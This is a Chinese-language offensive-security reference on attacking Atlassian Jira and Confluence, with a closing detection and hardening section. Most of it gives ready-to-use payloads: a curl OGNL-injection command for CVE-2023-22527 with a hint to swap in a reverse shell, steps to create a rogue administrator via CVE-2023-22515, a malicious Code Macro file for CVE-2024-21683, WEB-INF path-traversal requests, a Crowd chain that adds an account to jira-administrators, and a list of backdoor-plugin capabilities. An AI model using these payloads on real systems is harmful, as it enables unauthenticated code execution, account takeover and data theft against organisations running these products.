---
attack_surface: [信息泄露, 认证/授权绕过, 注入类]
impact: [远程代码执行, 信息泄露, 权限提升, 身份伪造]
risk_level: 严重
---

# Atlassian Jira & Confluence — 匿名探测、未认证 RCE 与 web-resource 路径遍历

> 关联文档：[File Inclusion-Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md) · [XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [Tomcat](../../Web%20Servers%20%26%20Middleware/Tomcat/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Atlassian Jira 与 Confluence 是企业内广泛部署的问题跟踪与协作平台：Jira 的核心外部面是 REST API（`/rest/api/2`、`/rest/api/3`）、web-resource 静态资源路由与插件体系，Confluence 在此之外还暴露 Velocity/OGNL 模板引擎与 Code Macro 扩展点。

典型攻击链是先做免认证信息收集——用 `mypermissions` 看匿名权限、用 `serverInfo` 锁版本、用 `user/picker` 与 `ViewUserHover.jspa` 枚举用户——再按版本选择 Confluence 的模板注入、Setup 重开或 Code Macro 上传类利用，或用 web-resource 路由的 `..::` 序列读取 `WEB-INF` 内的已知文件，最后借插件体系维持访问。

本文涉及的名词：`mypermissions` 是返回当前身份权限集的 REST 端点；web-resource 路由是 Atlassian 产品把 `::` 当作转义斜杠的静态资源分发机制；service desk 是 Jira Service Management 的客户门户；插件模块（REST、Servlet、Macro）是 Atlassian SDK 定义的扩展类型。

## 1.1 攻击面

| 层次 | 入口 | 可做的事 |
|---|---|---|
| REST API | `/rest/api/2/mypermissions`、`/rest/api/3/mypermissions`、`/rest/api/2/serverInfo`、`/rest/api/2/user/picker` | 匿名权限探测、版本指纹、用户名枚举 |
| 认证初始化 | `/server-info.action`、`/setup/setupadministrator.action`（Confluence） | 翻转 setup 状态、创建管理员 |
| 模板与宏 | `/template/aui/text-inline.vm`、Code Macro 的 `.lang` 上传（Confluence） | 未认证 OGNL 求值、管理员 RCE |
| web-resource 路由 | `/download/resources/<key>/…`、`/s/<random>/_/…` | 用 `..::` 或 `;` 读取 Tomcat 上下文内文件 |
| 插件 | REST、Servlet、Macro 模块 | 存储型 XSS、后门持久化 |
| 客户门户 | service desk 登录页 | 暴露面线索 |

需要区分产品：0x05 的三个 CVE 均为 Confluence 专属，Jira 本体不适用；0x06 的 web-resource 路由（CVE-2026-21589）影响 Bitbucket Data Center、Confluence Data Center、Jira Service Management Data Center、Jira Software Data Center、Bamboo Data Center、Crowd Data Center、Crucible 与 Fisheye；0x06 的验证脚本覆盖 Jira、Confluence、Bitbucket 三者的资源键与路径前缀。

## 1.2 分类依据

按触发机制归类，不按产品归类。同一章内可能出现多个产品，但每个技术点的判定条件写在对应小节。

| 触发机制 | 承载章节 | 代表技术 |
|---|---|---|
| 信息泄露 | 0x03、0x04、0x06 | `mypermissions` 匿名权限、`serverInfo` 版本、`user/picker` 与 `ViewUserHover.jspa` 用户枚举、web-resource 文件读取 |
| 认证/授权绕过 | 5.2 | CVE-2023-22515 翻转 `setupComplete` 创建管理员 |
| 注入类 | 5.1、5.3 | CVE-2023-22527 的 Velocity/OGNL 求值、CVE-2024-21683 的 Rhino 脚本执行 |
| 客户端利用 | 0x07 | 插件宏对用户输入的直接反射 |
| 配置缺陷/供应链 | 0x08 | 恶意插件与插件安装信任 |

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 产品与版本

先分清目标产品：Jira、Confluence、Bitbucket 的 web-resource 资源键与路径前缀不同，§6.2 给出三者的请求差异。

Jira 的版本、构建号与服务器标题可用 `GET /rest/api/2/serverInfo` 获取；Atlassian 在 Jira Data Center 与 [Cloud REST API v2](https://developer.atlassian.com/cloud/jira/platform/rest/v2/api-group-server-info/) 文档中均记录该端点，匿名可达性仍依部署而定，详见 §4.1。

Confluence 侧的版本核对以各 CVE 小节给出的区间为准；CVE-2024-21683 还需对照 Rapid7 条目 [Rapid7 模块页](https://www.rapid7.com/db/modules/exploit/multi/http/atlassian_confluence_rce_cve_2024_21683/)。

### 2.1.2 service desk 暴露面

Jira Service Management 的客户门户（service desk）登录页：`https://<company>.atlassian.net/servicedesk/customer/user/login`。公网匿名可达即是暴露线索；门户背后的项目可见性、自助建单能力需进一步确认。

### 2.1.3 自动化枚举

[Jiraffe](https://github.com/0x48piraj/Jiraffe) 与 [jira_scan](https://github.com/bcoles/jira_scan) 是两个公开的 Jira 自动化枚举工具，可用于手工端点探测前的批量筛查。不同工具的枚举范围与适用版本以各自仓库说明为准。

## 2.2 前置条件与限制

| 技术 | 所需条件 | 关键限制 |
|---|---|---|
| `mypermissions` 匿名权限探测 | 端点允许匿名访问；Cloud 版自 2019-02-01 起要求权限参数 | 返回的是当前身份权限；参数写法存在三处不一致 |
| `serverInfo` 版本探测 | 部署允许匿名访问该端点 | Atlassian 在 Data Center 与 Cloud 文档中均记录；匿名可达性依部署而定 |
| `user/picker` 用户名枚举（CVE-2019-3403） | Jira < 7.13.3；8.0.0–8.0.3；8.1.0 | 需用 total 非零且 users 有内容确认 |
| `ViewUserHover.jspa` 用户枚举（CVE-2020-14181） | Jira < 7.13.6；8.0.0–8.5.6；8.6.0–8.11.x | 需与随机用户名的输出对比，排除统一错误页 |
| CVE-2023-22527 | Confluence Data Center/Server 8.0.x–8.5.3 & 8.4.5 | 未认证；`x-cmd` 为空即未命中 |
| CVE-2023-22515 | 公网可达的 Confluence Data Center/Server 8.0.0–8.5.1 | 两步请求（GET 翻转 setupComplete + POST 建管理员）；表单字段必须齐全 |
| CVE-2024-21683 | Confluence 管理员会话（可能还需 Secure Administrator Sessions 提权） | 受影响版本见 5.3.3；上传时触发 |
| web-resource 遍历 | 未认证；资源的 location 声明以 `/` 结尾 | 只能读 Tomcat 上下文内的已知文件，不能列目录、不能跳出上下文 |
| Crowd 凭据链 | Jira 集成 Crowd；Crowd 服务可达且接受来源 IP | IP 白名单可阻断；不等于 OS 命令执行 |
| CVE-2021-26086 | 旧版 Jira；`;` 路径参数可用 | 仅限特定文件；以 `200` 且响应含 `<web-app` 判定 |
| 插件 XSS | 插件已安装并启用，且目标页面渲染该插件输出 | 需要浏览器上下文（用户查看被注入页面） |
| 后门插件 | 能以插件形式安装并启用 | 安装入口与所需权限需按目标部署确认 |

# 0x03 匿名权限探测（mypermissions）

## 3.1 mypermissions 端点

### 3.1.1 机制

Jira 允许任意用户——无论是否已认证——通过 `GET /rest/api/2/mypermissions` 或 `GET /rest/api/3/mypermissions` 查询自身权限集。响应中的 `havePermission` 反映当前身份实际持有的权限。未认证用户持有权限、或已认证用户持有非预期权限，都构成安全线索，可能对应可提交的漏洞。

2019-02-01 的变更公告要求该端点携带权限参数，以显式指定要查询的权限：[Atlassian 变更公告](https://developer.atlassian.com/cloud/jira/platform/change-notice-get-my-permissions-requires-permissions-query-parameter/#change-notice---get-my-permissions-resource-will-require-a-permissions-query-parameter)。

### 3.1.2 怎么用（payload 原样）

> 参数写法提示：原文在此处不一致——说明文字把参数写作 `'permission'`，示例 URL 使用 `permissions=`，而下方检测命令未携带该参数。本节按原文保留三处写法，未做统一。

可查询的权限名如下：

- ADD_COMMENTS
- ADMINISTER
- ADMINISTER_PROJECTS
- ASSIGNABLE_USER
- ASSIGN_ISSUES
- BROWSE_PROJECTS
- BULK_CHANGE
- CLOSE_ISSUES
- CREATE_ATTACHMENTS
- CREATE_ISSUES
- CREATE_PROJECT
- CREATE_SHARED_OBJECTS
- DELETE_ALL_ATTACHMENTS
- DELETE_ALL_COMMENTS
- DELETE_ALL_WORKLOGS
- DELETE_ISSUES
- DELETE_OWN_ATTACHMENTS
- DELETE_OWN_COMMENTS
- DELETE_OWN_WORKLOGS
- EDIT_ALL_COMMENTS
- EDIT_ALL_WORKLOGS
- EDIT_ISSUES
- EDIT_OWN_COMMENTS
- EDIT_OWN_WORKLOGS
- LINK_ISSUES
- MANAGE_GROUP_FILTER_SUBSCRIPTIONS
- MANAGE_SPRINTS_PERMISSION
- MANAGE_WATCHERS
- MODIFY_REPORTER
- MOVE_ISSUES
- RESOLVE_ISSUES
- SCHEDULE_ISSUES
- SET_ISSUE_SECURITY
- SYSTEM_ADMIN
- TRANSITION_ISSUES
- USER_PICKER
- VIEW_AGGREGATED_DATA
- VIEW_DEV_TOOLS
- VIEW_READONLY_WORKFLOW
- VIEW_VOTERS_AND_WATCHERS
- WORK_ON_ISSUES

示例：`https://your-domain.atlassian.net/rest/api/2/mypermissions?permissions=BROWSE_PROJECTS,CREATE_ISSUES,ADMINISTER_PROJECTS`

```bash
#Check non-authenticated privileges
curl https://jira.some.example.com/rest/api/2/mypermissions | jq | grep -iB6 '"havePermission": true'
```

### 3.1.3 条件与失败场景

- 该端点返回的是请求者自身权限，不是任意用户的权限；要证明越权，需要确认匿名或低权身份实际拿到了本不应有的权限。
- 2019-02-01 的变更公告面向 Cloud 版；Server/Data Center 是否强制该参数、`api/2` 与 `api/3` 的响应差异，需要按部署验证。
- 检测命令未带参数；若目标按公告强制 `permissions`，按示例 URL 的形式补上权限名再测。
- `grep -iB6` 只保留 `havePermission: true` 前后 6 行上下文，便于查看权限名；完整 JSON 仍应留存复核。

# 0x04 未认证版本与用户枚举

## 4.1 三个匿名信息端点

### 4.1.1 机制

- **serverInfo 版本泄露**：`GET /rest/api/2/serverInfo` 返回 `version`、`versionNumbers`、`buildNumber`、`buildDate` 与 `serverTitle`。Atlassian 为 Jira Data Center 记录该端点 [serverInfo 文档](https://developer.atlassian.com/server/jira/platform/rest/v10000/api-group-serverinfo/)；匿名访问是否成功取决于部署配置，依赖 buildNumber 前先验证响应。
- **user picker 用户名枚举（CVE-2019-3403）**：`GET /rest/api/2/user/picker?query=` 在旧版 Jira Server 构建中存在错误的授权检查。JSON 响应同时含 `"users":`、`"total":`、`"header":` 且 `total` 非零，说明匿名用户可枚举用户名。[JRASERVER-69242](https://jira.atlassian.com/browse/JRASERVER-69242) · nuclei 模板 [CVE-2019-3403 模板](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2019/CVE-2019-3403.yaml)。
- **ViewUserHover 用户枚举（CVE-2020-14181）**：`GET /secure/ViewUserHover.jspa` 在受影响的 Server/Data Center 版本允许未认证用户枚举用户。响应含 `user-hover-details` 说明端点可达；加上 `?username=` 候选名，并与随机名的输出对比。[JRASERVER-71560](https://jira.atlassian.com/browse/JRASERVER-71560) · nuclei 模板 [CVE-2020-14181 模板](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-14181.yaml)。

### 4.1.2 怎么用（payload 原样）

```bash
curl -s https://jira.example/rest/api/2/serverInfo | jq '{version,buildNumber,serverTitle}'
curl -s 'https://jira.example/rest/api/2/user/picker?query=a' | jq '.total, .users[].name'
curl -s 'https://jira.example/secure/ViewUserHover.jspa?username=admin' | grep -c user-hover-details
```

三条命令分别做三件事：第一条取出版本、构建号与服务器标题；第二条输出 `total` 与用户名列表；第三条统计 `user-hover-details` 的出现次数，非零表示端点返回了用户悬浮信息。

### 4.1.3 条件与失败场景

- `serverInfo` 若返回 `401`、`403` 或跳转登录页，说明匿名不可达，不能把版本判断建立在空响应或错误页上。
- `user/picker` 受影响版本为 Jira < 7.13.3、8.0.0–8.0.3、8.1.0（nuclei 模板描述）；需要用 `total` 非零且 `users` 数组有内容来确认，而不是只看 HTTP 200。
- `ViewUserHover.jspa` 受影响版本为 Jira < 7.13.6、8.0.0–8.5.6、8.6.0–8.11.x（nuclei 模板描述）；必须用随机用户名做基线：若候选名与随机名的响应结构完全一致，说明端点未区分用户存在性，不能据此确认枚举。
- 统一的错误页或登录跳转会让单条命令产生误判，至少用两种身份或两个名字对比后再下结论。

# 0x05 Confluence 未认证与认证后利用

以下三节均为 Confluence 专属，CVE 编号、端点与前置条件不可与 Jira 互换。

## 5.1 CVE-2023-22527 — 未认证模板/OGNL 注入

### 5.1.1 机制

影响 Confluence Data Center/Server 8.0.x–8.5.3 & 8.4.5。存在漏洞的 Velocity 模板 `text-inline.vm` 允许未认证的 OGNL 求值 [Atlassian 公告](https://confluence.atlassian.com/security/cve-2023-22527-rce-remote-code-execution-vulnerability-in-confluence-datacenter-and-confluence-server-1333990257.html)。PoC 中的命令以 `confluence` 用户身份执行。

### 5.1.2 怎么用（payload 原样）

```bash
curl -k -X POST "https://confluence.target.com/template/aui/text-inline.vm" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'label=aaa%27%2b#request.get("KEY_velocity.struts2.context").internalGet("ognl").findValue(#parameters.poc[0],{})%2b%27&poc=@org.apache.struts2.ServletActionContext@getResponse().setHeader("x-cmd",(new+freemarker.template.utility.Execute()).exec({"id"}))'
```

响应头 `x-cmd` 会包含命令输出。把 `id` 换成反弹 shell payload 即可。

扫描器：nuclei 模板 `http/cves/2023/CVE-2023-22527.yaml`，随 nuclei-templates ≥9.7.5 提供。

### 5.1.3 条件与失败场景

- 版本必须落在 `8.0.x–8.5.3 & 8.4.5` 内；该版本串按原样保留，`8.4.5` 的归属以厂商公告为准 [Atlassian 公告](https://confluence.atlassian.com/security/cve-2023-22527-rce-remote-code-execution-vulnerability-in-confluence-datacenter-and-confluence-server-1333990257.html)。
- `x-cmd` 为空表示 payload 未被求值：模板不存在、目标已修复，或请求未命中 Struts2/Velocity 上下文。
- 请求以表单体提交，`label` 与 `poc` 两个参数必须保持 URL 编码形式；换用 JSON 或改写编码会改变 payload 语义。
- 命令以 Confluence 服务账户（`confluence` 用户）执行，可触达的文件与网络范围取决于该账户权限。

## 5.2 CVE-2023-22515 — Setup 重开建管理员

### 5.2.1 机制

公网可达的 Confluence Data Center/Server 8.0.0–8.5.1 允许翻转 `setupComplete` 并重新运行 `/setup/setupadministrator.action`，创建新的管理员账户 [CISA AA23-289A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-289a)。CISA AA23-289A 记录了该漏洞的在野利用。

### 5.2.2 怎么用（payload 原样）

1. `GET /server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false`（未认证；一次请求翻转 setup 标志并确认可达）。
2. `POST /setup/setupadministrator.action`，`Content-Type: application/x-www-form-urlencoded`，`X-Atlassian-Token: no-check`，表单字段 `username`、`fullName`、`email`、`password`、`confirm`、`setup-next-button=Next`。
3.（可选）`POST /setup/finishsetup.action`，`X-Atlassian-Token: no-check`，空表单体，完成安装。

公开 PoC（vulhub）给出了上述完整请求；不同版本/部署的表单字段以目标实例页面为准。

### 5.2.3 条件与失败场景

- 要求实例可从公网访问，且版本落在 8.0.0–8.5.1；已修复实例无法完成第 1 步的标志翻转。
- 表单字段必须齐全：第 1 步的 bootstrapStatusProvider.applicationConfig.setupComplete，第 2 步的 username、fullName、email、password、confirm、setup-next-button；缺项会被表单校验拒绝。
- 成功标志是能以新创建的管理员账户登录 Confluence 管理界面；失败常见于 setup 已完成且不可翻转、实例已打补丁、或字段未通过校验。

## 5.3 CVE-2024-21683 — 管理员 Code Macro 上传 RCE

### 5.3.1 机制

Confluence 管理员可通过 **Configure Code Macro** 上传精心构造的语言定义；受影响版本会把受污染内容交给 Rhino 脚本引擎，导致 RCE [Rapid7 模块页](https://www.rapid7.com/db/modules/exploit/multi/http/atlassian_confluence_rce_cve_2024_21683/)。

### 5.3.2 怎么用（payload 原样）

```xml
<?xml version="1.0"?>
<languages>
  <language key="pwn" name="pwn" namespace="java.lang">
    <tokens>
      <token scope="normal">${"".getClass().forName("java.lang.Runtime").getRuntime().exec("id")}</token>
    </tokens>
  </language>
</languages>
```

触发方式：以管理员身份 GET /admin/plugins/newcode/configure.action 取 macro CSRF token，再 POST /admin/plugins/newcode/addlanguage.action（multipart/form-data，字段 atl_token、languageFile、newLanguageName）；Rhino 在解析上传的语言定义时执行 payload。Metasploit 模块 `exploit/multi/http/atlassian_confluence_rce_cve_2024_21683` 自动化认证、上传与执行。

### 5.3.3 条件与失败场景

- 前提是拥有 Confluence 管理员权限；普通用户无法进入 Configure Code Macro。
- 受影响版本（逐版本表出处：[CONFSERVER-95832](https://jira.atlassian.com/browse/CONFSERVER-95832)）：< 7.17 全部版本，以及 7.17.0–7.17.5、7.18.0–7.18.3、7.19.0–7.19.21、7.20.0–7.20.3、8.0.0–8.0.4、8.1.0–8.1.4、8.2.0–8.2.3、8.3.0–8.3.4、8.4.0–8.4.5、8.5.0–8.5.8、8.6.0–8.6.2、8.7.0–8.7.2、8.8.0–8.8.1、8.9.0；修复版本 8.9.1、8.5.9 LTS、7.19.22 LTS。
- 上传 .lang 文件时，addlanguage.action 会把文件交给 Rhino 解析，payload 在解析阶段执行；Metasploit 模块的 upload_payload 就是利用点，无需再在 Code Macro 正文中选用该语言。
- 上传入口为 /admin/plugins/newcode/configure.action（取 CSRF）与 /admin/plugins/newcode/addlanguage.action（multipart：atl_token、languageFile、newLanguageName）；具体字段以目标版本页面为准。

# 0x06 Atlassian web-resource 路径遍历

## 6.1 机制

Atlassian 的 web-resource 路由（CVE-2026-21589）把 `::` 当作转义后的斜杠，影响上述八款 Data Center 产品。在受影响的 Data Center 应用中，`Router.unescapeSlashes()` 会在 `ResourceServingHelpers.getResourceRelativeToWebResource()` 把相对路径交给 `createResourceWithRelativePath()` 之前，把它还原成 `/`。声明 location 以 `/` 结尾的资源可以提供基路径；在资源名中放入 `..::` 组件，即可到达已部署的 [Tomcat](../../Web%20Servers%20%26%20Middleware/Tomcat/README.md) 应用上下文下的已知文件，包括受保护的 `WEB-INF` 文件。

这是**未认证文件读取**，不是任意主机文件读取：研究者无法逃出 Tomcat 上下文，该原语也不能列目录或发现未知文件名。通用路径规范化问题见 [文件包含与路径遍历](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)。

```text
/download/resources/<resource-key>/<prefix>/..::..::…::WEB-INF::web.xml
                                   └─ 声明 location 以 / 结尾的资源提供基路径
```

## 6.2 怎么用（三产品 payload 原样）

例如，Jira 的 `jira.webresources:color-picker-popup` 资源把 `images/` 前缀映射到 `/includes/jquery/plugins/colorpicker/images/`。这些请求用于测试上下文内的已知文件；发送时要在 HTTP 路径中保留穿越序列（curl 使用 `--path-as-is`）。Confluence 与 Bitbucket 的资源键和前缀不同；Bitbucket 的示例读取 `urlrewrite.xml`，因为 `web.xml` 在该产品上被拦截。

```bash
curl --path-as-is 'https://jira.example/download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::..::WEB-INF::web.xml'
curl --path-as-is 'https://confluence.example/s/1/_/download/resources/com.atlassian.confluence.plugins.dashboard-actions/images/..::..::..::..::..::..::..::..::WEB-INF::web.xml'
curl --path-as-is 'https://bitbucket.example/s/1.0/_/download/resources/com.atlassian.bitbucket.server.bitbucket-webpack-INTERNAL:avatar/avatar/..::..::..::..::..::WEB-INF::urlrewrite.xml'
```

## 6.3 Crowd 凭据链

当 Jira 与 Crowd 集成时，一个已知目标是 `WEB-INF/classes/crowd.properties`。该文件可能包含 `application.name`、明文 `application.password` 与 Crowd 服务 URL。若该服务可达且接受来源 IP，泄露的应用凭据可以认证到 Crowd 的用户管理 REST API：`POST /crowd/rest/usermanagement/1/user` 创建账户，`POST /crowd/rest/usermanagement/1/group/user/direct?groupname=jira-administrators` 将其加入 Jira 管理员组。

Crowd 的 IP 白名单可以阻断这条直接跳板；文件读取与该链都不意味着 OS 级代码执行。

## 6.4 旧版 `;` 路径参数变体（CVE-2021-26086）

更旧的 Jira 专用变体不需要资源键。在 `/s/<random>/_/` 静态前缀后加 `;` 路径参数，匿名用户即可读取特定文件，例如 `/s/<random>/_/;/WEB-INF/web.xml`。若 `200` 响应包含 `<web-app` 与 `</web-app>`，说明实例受影响。Atlassian 将其跟踪为 [JRASERVER-72695](https://jira.atlassian.com/browse/JRASERVER-72695)（CVE-2021-26086）；nuclei 模板 [CVE-2021-26086 模板](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-26086.yaml)。

```bash
curl --path-as-is 'https://jira.example/s/abc123/_/;/WEB-INF/web.xml'
```

## 6.5 验证脚本与失败边界

watchTowr 的 [CVE-2026-21589 验证脚本](https://github.com/watchtowrlabs/watchTowr-vs-Atlassian-CVE-2026-21589/blob/main/watchTowr-vs-Atlassian-CVE-2026-21589.py) 会发送三个产品各自的请求，并检查产品特定的响应标记。用法：

```bash
python3 watchTowr-vs-Atlassian-CVE-2026-21589.py -H https://jira.example/
```

脚本会关闭 TLS 证书校验，结果需与实际响应和部署环境复核；只在授权目标上运行。

边界与失败场景：

- 未认证文件读取，不能列目录、不能发现未知文件名、不能逃出 Tomcat 上下文。
- 三个产品的资源键与路径前缀不同；直接套用 Jira 的 URL 打 Confluence 或 Bitbucket 会失败。
- Bitbucket 上 `web.xml` 被拦截，需要改读 `urlrewrite.xml`。
- Crowd 链受 IP 白名单与 Crowd 可达性限制，且不提供 OS 命令执行。
- `;` 变体仅适用于旧版 Jira 的特定文件；判定要求响应体同时含 `<web-app` 与 `</web-app>`。

# 0x07 Atlassian 插件模块与 XSS

Atlassian SDK 的插件体系把扩展点分成多种模块；审计第三方插件时，先看它暴露了哪类端点。cyllective 的 [Auditing Atlassian Plugins](https://cyllective.com/blog/posts/atlassian-audit-plugins) 与 SDK 的 [Plugin modules](https://developer.atlassian.com/server/framework/atlassian-sdk/plugin-modules/) 文档列出了常见类型。

## 7.1 插件模块类型与机制

- **[REST Plugin Module](https://developer.atlassian.com/server/framework/atlassian-sdk/rest-plugin-module)**：暴露 RESTful API 端点。
- **[Servlet Plugin Module](https://developer.atlassian.com/server/framework/atlassian-sdk/servlet-plugin-module/)**：把 Java servlet 作为插件的一部分部署。
- **[Macro Plugin Module](https://developer.atlassian.com/server/confluence/macro-module/)**：实现 Confluence 宏，即参数化的 HTML 模板。

这些模块都可能反射用户输入。宏是最直观的一类：宏参数被直接拼进返回的 HTML 时，就是 XSS；cyllective 的 Hello World 示例把 payload 存入宏参数并随页面渲染，属于存储型 XSS。

## 7.2 怎么用（Macro 插件示例原样）

```java
package com.atlassian.tutorial.macro;

import com.atlassian.confluence.content.render.xhtml.ConversionContext;
import com.atlassian.confluence.macro.Macro;
import com.atlassian.confluence.macro.MacroExecutionException;

import java.util.Map;

public class helloworld implements Macro {

    public String execute(Map<String, String> map, String body, ConversionContext conversionContext) throws MacroExecutionException {
        if (map.get("Name") != null) {
            return ("<h1>Hello " + map.get("Name") + "!</h1>");
        } else {
            return "<h1>Hello World!<h1>";
        }
    }

    public BodyType getBodyType() { return BodyType.NONE; }

    public OutputType getOutputType() { return OutputType.BLOCK; }
}
```

这是教学示例，不是某个产品的现成漏洞；它展示的是 `execute()` 直接拼接 `map.get("Name")` 的写法。

## 7.3 条件与失败场景

- XSS 成立的前提是该插件已被安装、启用，并且目标页面会渲染该宏；单纯的示例代码没有攻击面。
- 示例中的 `map.get("Name")` 未经编码就进入 `<h1>`，任何能控制宏参数的用户都可注入 HTML 或脚本；payload 随页面内容保存，其他用户查看时执行。
- 找到 XSS 后，可用 Confluence 的 payload 集合扩大影响：[cyllective pocs/Confluence](https://github.com/cyllective/pocs/tree/main/Confluence)。XSS 的上下文分类与利用面见 [XSS](../../User%20input/Reflected%20Values/XSS/README.md)。
- 宏的渲染上下文与编码策略因 Confluence 版本和插件实现而异；同一种拼接写法不保证在所有主题或输出类型下都可触发。

# 0x08 后门插件

## 8.1 机制

恶意 Jira/Confluence 插件以插件身份在服务端执行，拥有应用进程能访问的数据与能力。cyllective 的文章 [Creating a Malicious Atlassian Plugin](https://cyllective.com/blog/posts/atlassian-malicious-plugin) 描述了这类插件的常见行为，代码示例在 [malfluence](https://github.com/cyllective/malfluence) 仓库。

## 8.2 能力清单

- **对管理员隐藏插件**：注入前端 JavaScript，把插件从管理员视图中隐藏。
- **外传附件与页面**：访问并外传其执行上下文可用的 Confluence 数据。
- **窃取会话令牌**：添加回显请求头的端点，并用 JavaScript 把会话数据发送过去。
- **命令执行**：服务端插件可以执行操作系统命令。
- **反弹 Shell**：或直接获得反弹 shell。
- **DOM 代理**：若 Confluence 位于内网，可通过有访问权的用户浏览器建立连接，并借此与命令执行服务通信。

## 8.3 条件与失败场景

- 前提是恶意插件能被安装并启用；安装入口与所需权限需按目标部署单独确认。
- 插件的破坏范围取决于其执行上下文与安装位置，同一插件在不同产品、不同版本上的数据访问面不同。
- DOM 代理依赖一名能访问该 Confluence 的用户在线浏览，用户不在线时该通道不可用。
- 插件行为可能被管理员插件清单、文件系统与出站流量审计发现，检测与清除要点见 §9.1 与 §9.2。

# 0x09 防御与工具

## 9.1 检测

| 信号 | 含义 |
|---|---|
| 匿名请求 `/rest/api/2/mypermissions` 且不带 `permissions` 参数 | 匿名权限探测 |
| 匿名请求 `/rest/api/2/serverInfo` | 版本与构建号侦察 |
| `/rest/api/2/user/picker?query=` 返回非零 `total` 与用户列表 | 用户名枚举 |
| `/secure/ViewUserHover.jspa?username=` 对候选名与随机名返回不同结构 | 用户枚举 |
| `POST /template/aui/text-inline.vm` 且请求体含 OGNL/`x-cmd` 特征 | CVE-2023-22527 利用尝试 |
| `GET` 或 `POST /server-info.action` 后紧跟 `POST /setup/setupadministrator.action` | CVE-2023-22515 利用尝试 |
| Configure Code Macro 出现新上传的 `.lang` 语言定义 | CVE-2024-21683 利用尝试 |
| `/download/resources/`、`/s/<random>/_/` 路径中出现 `..::`、`;` 或 `WEB-INF` | web-resource 路径遍历 |
| 新增或变更的插件、插件发起的异常出站连接 | 后门插件线索 |

## 9.2 加固

1. **按公开公告与漏洞条目升级**：Confluence 的 5.1–5.3 与 Jira 的 4.1、6.4 以厂商修复版本为准，出处见 [Atlassian 公告](https://confluence.atlassian.com/security/cve-2023-22527-rce-remote-code-execution-vulnerability-in-confluence-datacenter-and-confluence-server-1333990257.html)、[CISA AA23-289A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-289a)、[Rapid7 模块页](https://www.rapid7.com/db/modules/exploit/multi/http/atlassian_confluence_rce_cve_2024_21683/)、[Rapid7 通告](https://www.rapid7.com/blog/post/etr-cve-2026-21589-critical-unauthenticated-arbitrary-file-access-in-atlassian-products/)、[JRASERVER-72695](https://jira.atlassian.com/browse/JRASERVER-72695)；CVE-2026-21589 的修复版本见 [Rapid7 通告](https://www.rapid7.com/blog/post/etr-cve-2026-21589-critical-unauthenticated-arbitrary-file-access-in-atlassian-products/)（Bitbucket 9.4.26/10.2.8/10.5.1，Confluence 9.2.26/10.2.19，Jira Service Management 5.12.40/10.3.26/11.3.12，Jira Software 9.12.40/10.3.26/11.3.12，Bamboo 10.2.24/12.1.12，Crowd 6.3.7/7.0.3/7.1.7/7.2.4，Crucible/Fisheye 4.9.15）。
2. **收紧匿名面**：确认 guest 权限最小化，关闭不必要的匿名 REST 访问；`mypermissions` 的匿名 `havePermission: true` 必须逐项复核。
3. **保护 setup 流程**：Confluence 不应把 `/server-info.action` 与 `/setup/*` 暴露到公网；已初始化实例需确保 `setupComplete` 不可被翻转。
4. **限制 web-resource 穿越**：在反向代理或 WAF 层拒绝路径中的 `..::`、`%3a%3a` 变体与 `;/WEB-INF` 组合，并禁止直接访问 `WEB-INF`。
5. **管理 Crowd 信任**：`crowd.properties` 不应保存可复用的明文口令；Crowd 用户管理 API 只允许白名单来源 IP，发现文件读取后立即轮换应用凭据。
6. **治理插件**：只允许管理员从可信来源安装插件，定期比对插件清单与安装时间线，移除不再维护的第三方插件。
7. **收敛 service desk**：客户门户若无需公网访问，限制来源网络或关闭匿名入口。
8. **监控与基线**：对上述检测信号建立告警，保留 Jira/Confluence 访问日志与插件变更记录。

## 9.3 工具

| 工具 | 用途 | 参考 |
|---|---|---|
| Jiraffe | Jira 自动化枚举 | [Jiraffe](https://github.com/0x48piraj/Jiraffe) |
| jira_scan | Jira 扫描 | [jira_scan](https://github.com/bcoles/jira_scan) |
| nuclei 模板 CVE-2019-3403 | `user/picker` 用户名枚举检测 | [CVE-2019-3403 模板](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2019/CVE-2019-3403.yaml) |
| nuclei 模板 CVE-2020-14181 | `ViewUserHover.jspa` 用户枚举检测 | [CVE-2020-14181 模板](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-14181.yaml) |
| nuclei 模板 CVE-2021-26086 | 旧版 Jira `;` 路径遍历检测 | [CVE-2021-26086 模板](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-26086.yaml) |
| nuclei 模板 CVE-2023-22527 | Confluence 未认证模板注入检测（`http/cves/2023/CVE-2023-22527.yaml`，nuclei-templates ≥9.7.5） | 内置模板 |
| Metasploit `exploit/multi/http/atlassian_confluence_rce_cve_2024_21683` | CVE-2024-21683 认证、上传与执行 | [Rapid7 模块页](https://www.rapid7.com/db/modules/exploit/multi/http/atlassian_confluence_rce_cve_2024_21683/) |
| watchTowr 验证脚本 | web-resource 文件读取的三产品验证 | [watchTowr 验证脚本](https://github.com/watchtowrlabs/watchTowr-vs-Atlassian-CVE-2026-21589/blob/main/watchTowr-vs-Atlassian-CVE-2026-21589.py) |
| curl + jq | 手工端点探测与 JSON 解析 | 系统自带 |

## 参考资料

- [1] Atlassian advisory – CVE-2023-22527 template injection RCE — [原文](https://confluence.atlassian.com/security/cve-2023-22527-rce-remote-code-execution-vulnerability-in-confluence-datacenter-and-confluence-server-1333990257.html)
- [2] CISA AA23-289A – Active exploitation of Confluence CVE-2023-22515 — [原文](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-289a)
- [3] Atlassian – 'mypermissions' resource requires a permissions query parameter — [原文](https://developer.atlassian.com/cloud/jira/platform/change-notice-get-my-permissions-requires-permissions-query-parameter/#change-notice---get-my-permissions-resource-will-require-a-permissions-query-parameter)
- [4] Auditing Atlassian Plugins, 53 0-Days Later — [原文](https://cyllective.com/blog/posts/atlassian-audit-plugins)
